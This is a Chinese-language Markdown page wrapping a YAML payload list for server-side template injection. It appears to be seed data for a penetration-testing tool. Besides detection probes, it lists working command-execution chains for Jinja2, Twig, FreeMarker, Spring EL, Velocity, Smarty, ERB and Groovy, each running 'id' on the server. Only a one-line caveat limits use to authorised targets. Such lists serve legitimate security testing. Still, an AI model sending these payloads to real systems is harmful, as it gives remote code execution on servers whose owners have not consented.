# SSTI 模板注入载荷

多模板引擎探测与 RCE 链载荷。

字段说明：`raw` 为载荷字符串，`ctx` 为适用上下文，`dbms` 为目标数据库，`indicator` 为响应命中特征，其余字段为上游分组的变体标注。载荷仅用于已授权目标，发送前先确认授权范围与影响预算。

```yaml
# SSTI payload expansion: more engines (detect + RCE chains)
seeds:
  ssti:
    detect:
      - raw: "{{7*'7'}}"
        indicator: "7777777"
        ctx: ["all"]
      - raw: "{{7*7}}"
        indicator: "49"
        ctx: ["all"]
      - raw: "${7*7}"
        indicator: "49"
        ctx: ["all"]
      - raw: "#{7*7}"
        indicator: "49"
        ctx: ["all"]
      - raw: "<%= 7*7 %>"
        indicator: "49"
        ctx: ["all"]
      - raw: "{{[0,1,2].length}}"
        indicator: "3"
        ctx: ["all"]
      - raw: "{{'a'.upper()}}"
        indicator: "A"
        ctx: ["all"]
      - raw: "{{7**7}}"
        indicator: "823543"
        ctx: ["all"]
      - raw: "${T(java.lang.Math).random()}"
        indicator: "0."
        ctx: ["all"]
    blind:
      - raw: "{{ cycler.__init__.__globals__.os.popen('id').read() }}"
        indicator: "uid="
        ctx: ["all"]
      - raw: "{{ lipsum.__globals__.os.popen('id').read() }}"
        indicator: "uid="
        ctx: ["all"]
      - raw: "{{ config.__class__.__init__.__globals__.os.popen('id').read() }}"
        indicator: "uid="
        ctx: ["all"]
      - raw: "{{['id']|filter('system')|join(',')}}"
        indicator: "uid="
        ctx: ["all"]
      - raw: "{{['id']|map('system')|join}}"
        indicator: "uid="
        ctx: ["all"]
      - raw: "${'freemarker.template.utility.Execute'?new()('id')}"
        indicator: "uid="
        ctx: ["all"]
      - raw: "${T(java.lang.Runtime).getRuntime().exec('id')}"
        indicator: "uid="
        ctx: ["all"]
      - raw: "#set($x=$rt.getClass().forName('java.lang.Runtime').getRuntime().exec('id'))"
        indicator: "uid="
        ctx: ["all"]
      - raw: "{system('id')}"
        indicator: "uid="
        ctx: ["all"]
      - raw: "${__import__('os').popen('id').read()}"
        indicator: "uid="
        ctx: ["all"]
      - raw: "<%= system(\\\"id\\\") %>"
        indicator: "uid="
        ctx: ["all"]
      - raw: "${groovy:Runtime.getRuntime().exec('id')}"
        indicator: "uid="
        ctx: ["all"]
```

整理自 aimy-skill 的 `payload_seeds/ssti.yml`（MIT，Copyright (c) 2026 yangdada863）。原 YAML 内容未改动，仅包入 Markdown。来源与许可见 `docs/third-party/aimy-skill/`。
